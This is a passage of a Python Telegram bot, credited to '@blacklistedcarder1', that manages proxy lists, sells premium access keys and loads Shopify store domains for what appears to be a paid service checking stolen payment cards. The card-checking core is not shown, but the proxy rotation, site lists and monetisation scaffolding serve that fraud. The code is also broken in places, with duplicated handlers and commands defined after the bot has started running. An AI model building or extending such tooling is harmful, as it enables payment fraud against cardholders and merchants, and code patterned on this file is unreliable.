            workers = list(pending)
        if session_key in active_sessions:
            await update_progress(user_id, status_msg.id, all_results, all_results['checked'])
    except Exception as e:
        await bot.send_message(user_id, premium_emoji(f"❌ Error: {e}"), parse_mode='html')
    finally:
        if session_key in active_sessions:
            del active_sessions[session_key]
        try:
            await status_msg.delete()
        except:
            pass
        await send_final_results(user_id, all_results)

@bot.on(events.NewMessage(pattern='/proxy'))
async def proxy_check_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 Maintenance mode."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>"), parse_mode='html')
        return
    proxies = load_proxies()
    if not proxies:
        await event.reply(premium_emoji("❌ No proxies to check."), parse_mode='html')
        return
    status_msg = await event.reply(premium_emoji(f"🔥 Checking {len(proxies)} proxies..."), parse_mode='html')
    alive_proxies = []
    dead_proxies = []
    batch_size = 50
    for i in range(0, len(proxies), batch_size):
        batch = proxies[i:i + batch_size]
        tasks = [test_proxy(proxy) for proxy in batch]
        results = await asyncio.gather(*tasks)
        for res in results:
            if res['status'] == 'alive':
                alive_proxies.append(res['proxy'])
            else:
                dead_proxies.append(res['proxy'])
        await status_msg.edit(
            premium_emoji(
                f"🔥 Checking proxies...\n\n"
                f"<b>Checked:</b> {len(alive_proxies) + len(dead_proxies)}/{len(proxies)}\n"
                f"<b>Alive:</b> {len(alive_proxies)}\n"
                f"<b>Dead:</b> {len(dead_proxies)}"
            ),
            parse_mode='html'
        )
    save_proxies(alive_proxies)
    summary = f"""✅ <b>Proxy Check Complete!</b>

<b>Total Proxies:</b> {len(proxies)}
<b>Alive:</b> {len(alive_proxies)}
<b>Removed:</b> {len(dead_proxies)}

<code>proxy.txt</code> has been updated with only working proxies."""
    await status_msg.edit(premium_emoji(summary), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/addproxy'))
async def add_proxy_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 Maintenance mode."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>"), parse_mode='html')
        return
    try:
        args = event.message.text.split('\n')
        if len(args) < 2:
            await event.reply(premium_emoji("❌ Usage: <code>/addproxy</code> followed by proxies, one per line."), parse_mode='html')
            return
        proxies_to_add = [line.strip() for line in args[1:] if line.strip()]
        if not proxies_to_add:
            await event.reply(premium_emoji("❌ No proxies provided."), parse_mode='html')
            return
        current_proxies = load_proxies()
        new_proxies = []
        for proxy in proxies_to_add:
            if proxy not in current_proxies:
                new_proxies.append(proxy)
        if not new_proxies:
            await event.reply(premium_emoji("⚠️ All provided proxies already exist."), parse_mode='html')
            return
        async with aiofiles.open(PROXY_FILE, 'a') as f:
            for proxy in new_proxies:
                await f.write(f"{proxy}\n")
        await event.reply(premium_emoji(f"✅ <b>Proxies Added!</b>\n\nAdded {len(new_proxies)} new proxies."), parse_mode='html')
    except Exception as e:
        await event.reply(premium_emoji(f"❌ Error: {e}"), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/chkproxy\s+'))
async def check_single_proxy_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 Maintenance mode."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>"), parse_mode='html')
        return
    proxy = event.message.text.split(' ', 1)[1].strip()
    if not proxy:
        await event.reply(premium_emoji("❌ Usage: <code>/chkproxy ip:port:user:pass</code>"), parse_mode='html')
        return
    status_msg = await event.reply(premium_emoji(f"🔄 Checking proxy: <code>{proxy}</code>..."), parse_mode='html')
    try:
        result = await test_proxy(proxy)
        if result['status'] == 'alive':
            await status_msg.edit(premium_emoji(f"✅ <b>Proxy is ALIVE!</b>\n\n<code>{proxy}</code>"), parse_mode='html')
        else:
            await status_msg.edit(premium_emoji(f"❌ <b>Proxy is DEAD!</b>\n\n<code>{proxy}</code>"), parse_mode='html')
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Error: {e}"), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/rmproxy\s+'))
async def remove_single_proxy_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 Maintenance mode."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>"), parse_mode='html')
        return
    args = event.message.text.split(' ', 1)
    if len(args) < 2:
        await event.reply(premium_emoji("❌ Usage: <code>/rmproxy ip:port</code>"), parse_mode='html')
        return
    proxy = args[1].strip()
    proxies = load_proxies()
    if proxy not in proxies:
        await event.reply(premium_emoji(f"❌ Proxy not found."), parse_mode='html')
        return
    new_proxies = [p for p in proxies if p != proxy]
    save_proxies(new_proxies)
    await event.reply(premium_emoji(f"✅ Proxy removed."), parse_mode='html')

@bot.on(events.NewMessage(pattern='/clearproxy'))
async def clear_proxy_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>"), parse_mode='html')
        return
    save_proxies([])
    await event.reply(premium_emoji("✅ All proxies cleared."), parse_mode='html')

@bot.on(events.NewMessage(pattern='/getproxy'))
async def get_proxy_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>"), parse_mode='html')
        return
    proxies = load_proxies()
    if not proxies:
        await event.reply(premium_emoji("❌ No proxies found."), parse_mode='html')
        return
    text = "🔌 <b>Your Proxies:</b>\n\n" + '\n'.join([f"• <code>{p}</code>" for p in proxies[:50]])
    if len(proxies) > 50:
        text += f"\n... and {len(proxies)-50} more."
    await event.reply(premium_emoji(text), parse_mode='html')

@bot.on(events.NewMessage(pattern='/gencode'))
async def gencode_command(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        await event.reply(premium_emoji("❌ Admin only."), parse_mode='html')
        return
    args = event.message.text.split(' ', 1)
    if len(args) < 2:
        await event.reply(premium_emoji("❌ Usage: <code>/gencode 7d/30d/unlimited</code>"), parse_mode='html')
        return
    plan = args[1].strip().lower()
    if plan not in ['7d', '30d', 'unlimited']:
        await event.reply(premium_emoji("❌ Invalid plan."), parse_mode='html')
        return
    code = generate_code(plan)
    await event.reply(premium_emoji(f"✅ <b>Code Generated!</b>\n\n<code>{code}</code>\n\nPlan: <b>{plan}</b>"), parse_mode='html')

@bot.on(events.NewMessage(pattern='/redeem'))
async def redeem_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    args = event.message.text.split(' ', 1)
    if len(args) < 2:
        await event.reply(premium_emoji("❌ Usage: <code>/redeem CODE</code>"), parse_mode='html')
        return
    code = args[1].strip().upper()
    if redeem_code(user_id, code):
        await event.reply(premium_emoji("✅ <b>Code redeemed successfully!</b>\n\nYou are now a premium user."), parse_mode='html')
    else:
        await event.reply(premium_emoji("❌ Invalid or already used code."), parse_mode='html')

@bot.on(events.NewMessage(pattern='/addpremium'))
async def add_premium_command(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        await event.reply(premium_emoji("❌ Admin only."), parse_mode='html')
        return
    args = event.message.text.split(' ', 1)
    if len(args) < 2:
        await event.reply(premium_emoji("❌ Usage: <code>/addpremium user_id</code>"), parse_mode='html')
        return
    target = args[1].strip()
    with open(PREMIUM_FILE, 'a') as f:
        f.write(f"{target}\n")
    await event.reply(premium_emoji(f"✅ User {target} added to premium."), parse_mode='html')

@bot.on(events.NewMessage(pattern='/removepremium'))
async def remove_premium_command(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        await event.reply(premium_emoji("❌ Admin only."), parse_mode='html')
        return
    args = event.message.text.split(' ', 1)
    if len(args) < 2:
        await event.reply(premium_emoji("❌ Usage: <code>/removepremium user_id</code>"), parse_mode='html')
        return
    target = args[1].strip()
    premium = load_premium_users()
    new_premium = [u for u in premium if u != target]
    with open(PREMIUM_FILE, 'w') as f:
        for u in new_premium:
            f.write(f"{u}\n")
    await event.reply(premium_emoji(f"✅ User {target} removed from premium."), parse_mode='html')

@bot.on(events.NewMessage(pattern='/premiumlist'))
async def premium_list_command(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        await event.reply(premium_emoji("❌ Admin only."), parse_mode='html')
        return
    premium = load_premium_users()
    if not premium:
        await event.reply(premium_emoji("📋 No premium users."), parse_mode='html')
        return
    text = "📋 <b>Premium Users:</b>\n\n" + '\n'.join([f"• <code>{u}</code>" for u in premium])
    await event.reply(premium_emoji(text), parse_mode='html')

@bot.on(events.NewMessage(pattern='/id'))
async def id_command(event):
    await event.reply(premium_emoji(f"👤 Your ID: <code>{event.sender_id}</code>"), parse_mode='html')

# ---------- CALLBACK HANDLERS ----------
@bot.on(events.CallbackQuery(pattern=b"pause"))
async def pause_handler(event):
    user_id = event.sender_id
    message_id = event.message_id
    session_key = f"{user_id}_{message_id}"
    if session_key in active_sessions:
        active_sessions[session_key]['paused'] = True
        await event.answer("⏸️ Paused")

@bot.on(events.CallbackQuery(pattern=b"resume"))
async def resume_handler(event):
    user_id = event.sender_id
    message_id = event.message_id
    session_key = f"{user_id}_{message_id}"
    if session_key in active_sessions:
        active_sessions[session_key]['paused'] = False
        await event.answer("▶️ Resumed")

@bot.on(events.CallbackQuery(pattern=b"stop"))
async def stop_handler(event):
    user_id = event.sender_id
    message_id = event.message_id
    session_key = f"{user_id}_{message_id}"
    if session_key in active_sessions:
        del active_sessions[session_key]
        await event.answer("🛑 Stopped")
        await event.edit(premium_emoji("🛑 <b>Checking stopped by user.</b>"), parse_mode='html')

async def auto_add_admins():
    for admin_id in ADMIN_IDS:
        admin_id_str = str(admin_id)
        premium_users = load_premium_users()
        if admin_id_str not in premium_users:
            with open(PREMIUM_FILE, 'a', encoding='utf-8') as f:
                f.write(f"{admin_id_str}\n")
            print(f"✅ Admin {admin_id_str} added to premium automatically!")

asyncio.get_event_loop().run_until_complete(auto_add_admins())
print("✅ Bot started successfully!")
print("⚡ Bot By: @blacklistedcarder1")
print(f"📡 APIs: {CHECKER_API_URLS}")

bot.run_until_disconnected()

# ========== PROXY COMMANDS ==========
@bot.on(events.NewMessage(pattern='/addproxy'))
async def add_proxy_handler(event):
    """Add proxies with validation"""
    if not is_admin(event.sender_id):
        await event.reply("❌ Admin only!")
        return
    
    await event.reply("📝 Send proxies (one per line):")
    
    try:
        response = await bot.conversation(event.sender_id).wait_event(events.NewMessage())
        proxy_text = response.message.text
        
        proxies = [p.strip() for p in proxy_text.split('\n') if p.strip()]
        
        valid_proxies = []
        invalid_count = 0
        working_proxies = []
        dead_proxies = []
        
        for proxy in proxies:
            if not validate_proxy_format(proxy):
                invalid_count += 1
                continue
            
            normalized = normalize_proxy(proxy)
            test_result = await test_proxy(normalized)
            
            if test_result['status'] == 'alive':
                working_proxies.append(normalized)
                valid_proxies.append(normalized)
            else:
                dead_proxies.append(normalized)
        
        # Save working proxies
        if valid_proxies:
            existing = load_proxies()
            existing.extend(valid_proxies)
            existing = list(set(existing))  # Remove duplicates
            save_proxies(existing)
        
        response_text = f"""✅ Proxy Addition Complete!

📊 Summary:
• Total Provided: {len(proxies)}
• Valid Format: {len(proxies) - invalid_count}
• Working: {len(working_proxies)}
• Dead: {len(dead_proxies)}
• Added: {len(valid_proxies)}"""
        
        await event.reply(response_text)
    except Exception as e:
        await event.reply(f"❌ Error: {str(e)}")

@bot.on(events.NewMessage(pattern='/gencodes'))
async def gen_codes_handler(event):
    """Generate bulk codes"""
    if not is_admin(event.sender_id):
        await event.reply("❌ Admin only!")
        return
    
    try:
        args = event.message.text.split()
        if len(args) < 3:
            await event.reply("Usage: /gencodes <plan> <count>\nExample: /gencodes 7d 100")
            return
        
        plan = args[1]
        count = int(args[2])
        
        if count > 1000:
            await event.reply("❌ Maximum 1000 codes per generation!")
            return
        
        if plan not in PLANS:
            await event.reply(f"❌ Invalid plan! Available: {', '.join(PLANS.keys())}")
            return
        
        codes = []
        for _ in range(count):
            code = generate_code(plan)
            codes.append(code)
        
        # Create file with codes
        filename = f"codes_{plan}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        with open(filename, 'w') as f:
            f.write('\n'.join(codes))
        
        response_text = f"""✅ Bulk Code Generation Complete!

📊 Summary:
• Plan: {plan}
• Generated: {count} codes
• File: {filename}"""
        
        await event.reply(response_text)
        
        # Send file
        await bot.send_file(event.sender_id, filename)
        
    except Exception as e:
        await event.reply(f"❌ Error: {str(e)}")

@bot.on(events.NewMessage(pattern='/proxy'))
async def check_proxies_handler(event):
    """Check all proxies"""
    if not is_admin(event.sender_id):
        await event.reply("❌ Admin only!")
        return
    
    proxies = load_proxies()
    if not proxies:
        await event.reply("❌ No proxies loaded!")
        return
    
    await event.reply(f"📊 Total Proxies: {len(proxies)}\n\nTesting...")
    
    working = 0
    dead = 0
    
    for proxy in proxies[:10]:  # Test first 10
        result = await test_proxy(proxy)
        if result['status'] == 'alive':
            working += 1
        else:
            dead += 1
    
    response = f"""✅ Proxy Check Complete!

📊 Summary (tested 10):
• Working: {working}
• Dead: {dead}
• Total: {len(proxies)}"""
    
    await event.reply(response)



# ========== NEW COMMAND: /chkproxy FILE ==========
@bot.on(events.NewMessage(pattern='/chkproxy'))
async def chkproxy_file_command(event):
    """Check proxies from uploaded TXT file"""
    user_id = event.sender_id
    if not is_admin(user_id):
        await event.reply("❌ Admin only!")
        return
    
    # Check if replying to a file
    if not event.is_reply:
        await event.reply("❌ Reply to a .txt file with proxies (one per line)")
        return
    
    reply_msg = await event.get_reply_message()
    if not reply_msg.document:
        await event.reply("❌ Please reply to a file!")
        return
    
    # Download file
    try:
        file_path = await bot.download_media(reply_msg.document)
        
        # Read proxies from file
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            proxies = [line.strip() for line in f if line.strip()]
        
        if not proxies:
            await event.reply("❌ No proxies found in file!")
            return
        
        status_msg = await event.reply(f"🔄 Testing {len(proxies)} proxies from file...")
        
        working = 0
        dead = 0
        results = []
        
        # Test proxies
        for proxy in proxies:
            result = await test_proxy(proxy)
            if result['status'] == 'alive':
                working += 1
                results.append(f"✅ {proxy}")
            else:
                dead += 1
                results.append(f"❌ {proxy}")
        
        # Create response
        response = f"""✅ Proxy File Check Complete!

📊 Summary:
• Total: {len(proxies)}
• Working: {working}
• Dead: {dead}
• Success Rate: {(working/len(proxies)*100):.1f}%

📋 Results:
{chr(10).join(results[:20])}"""
        
        if len(results) > 20:
            response += f"\n... and {len(results)-20} more"
        
        await status_msg.edit(response)
        
        # Clean up
        os.remove(file_path)
        
    except Exception as e:
        await event.reply(f"❌ Error: {str(e)}")

# ========== NEW COMMAND: /genkey ==========
@bot.on(events.NewMessage(pattern='/genkey'))
async def genkey_command(event):
    """Owner-only command to generate single or bulk keys"""
    user_id = event.sender_id
    
    # Only owner can use this
    if user_id != ADMIN_IDS[0]:
        await event.reply("❌ Owner only!")
        return
    
    args = event.message.text.split()
    
    if len(args) < 2:
        await event.reply("""❌ Usage:
/genkey <plan> - Generate 1 key
/genkey <plan> <count> - Generate multiple keys

Plans: 7d, 30d, unlimited
Example: /genkey 7d 100""")
        return
    
    plan = args[1].strip().lower()
    count = 1
    
    if len(args) >= 3:
        try:
            count = int(args[2])
            if count < 1 or count > 1000:
                await event.reply("❌ Count must be between 1 and 1000")
                return
        except:
            await event.reply("❌ Invalid count!")
            return
    
    if plan not in ['7d', '30d', 'unlimited']:
        await event.reply("❌ Invalid plan! Use: 7d, 30d, or unlimited")
        return
    
    # Generate keys
    status_msg = await event.reply(f"🔄 Generating {count} keys for {plan}...")
    
    codes = []
    for i in range(count):
        code = generate_code(plan)
        codes.append(code)
    
    if count == 1:
        # Single key - send directly
        response = f"""✅ Key Generated!

📝 Key: <code>{codes[0]}</code>
📅 Plan: {plan}
⏰ Created: {datetime.now().strftime('%d/%m/%Y %H:%M:%S')}"""
        await status_msg.edit(premium_emoji(response), parse_mode='html')
    else:
        # Bulk keys - create file
        filename = f"keys_{plan}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        with open(filename, 'w', encoding='utf-8') as f:
            for code in codes:
                f.write(f"{code}\n")
        
        response = f"""✅ Keys Generated!

📊 Summary:
• Plan: {plan}
• Count: {count}
• Created: {datetime.now().strftime('%d/%m/%Y %H:%M:%S')}

📁 File attached with all keys"""
        
        await status_msg.edit(premium_emoji(response), parse_mode='html')
        await bot.send_file(user_id, filename)
        os.remove(filename)


# ========== START BOT - FIXED VERSION ==========
if __name__ == '__main__':
    print("\n🎉 Bot is now running... Press Ctrl+C to stop\n")
    try:
        print("✅ Bot is listening for messages...")
        bot.run_until_disconnected()
    except KeyboardInterrupt:
        print("\n✅ Bot stopped gracefully")
    except Exception as e:
        print(f"❌ Error: {e}")
        import traceback
        traceback.print_exc()


# ========== NEW COMMAND: /addsite FILE ==========
@bot.on(events.NewMessage(pattern='/addsite'))
async def addsite_file_command(event):
    """Add sites from uploaded TXT file or single site"""
    user_id = event.sender_id
    if not is_admin(user_id):
        await event.reply("❌ Admin only!")
        return
    
    # Check if replying to a file
    if event.is_reply:
        reply_msg = await event.get_reply_message()
        if reply_msg.document:
            # File upload mode
            try:
                file_path = await bot.download_media(reply_msg.document)
                
                # Read sites from file
                with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    new_sites = [line.strip() for line in f if line.strip()]
                
                if not new_sites:
                    await event.reply("❌ No sites found in file!")
                    return
                
                # Load existing sites
                existing_sites = load_sites()
                
                # Add new sites (avoid duplicates)
                added = 0
                duplicates = 0
                for site in new_sites:
                    if site not in existing_sites:
                        existing_sites.append(site)
                        added += 1
                    else:
                        duplicates += 1
                
                # Save sites
                save_sites(existing_sites)
                
                response = f"""✅ Sites Added from File!

📊 Summary:
• Total in file: {len(new_sites)}
• Added: {added}
• Duplicates: {duplicates}
• Total sites now: {len(existing_sites)}"""
                
                await event.reply(response)
                
                # Clean up
                os.remove(file_path)
                
            except Exception as e:
                await event.reply(f"❌ Error: {str(e)}")
        else:
            await event.reply("❌ Please reply to a .txt file!")
    else:
        # Single site mode
        args = event.message.text.split(' ', 1)
        if len(args) < 2:
            await event.reply("""❌ Usage:
/addsite <site> - Add single site
Or reply to .txt file with /addsite

Example:
/addsite example.myshopify.com""")
            return
        
        site = args[1].strip()
        existing_sites = load_sites()
        
        if site in existing_sites:
            await event.reply(f"⚠️ Site already exists: {site}")
            return
        
        existing_sites.append(site)
        save_sites(existing_sites)
        
        await event.reply(f"""✅ Site Added!

📝 Site: {site}
📊 Total sites: {len(existing_sites)}""")

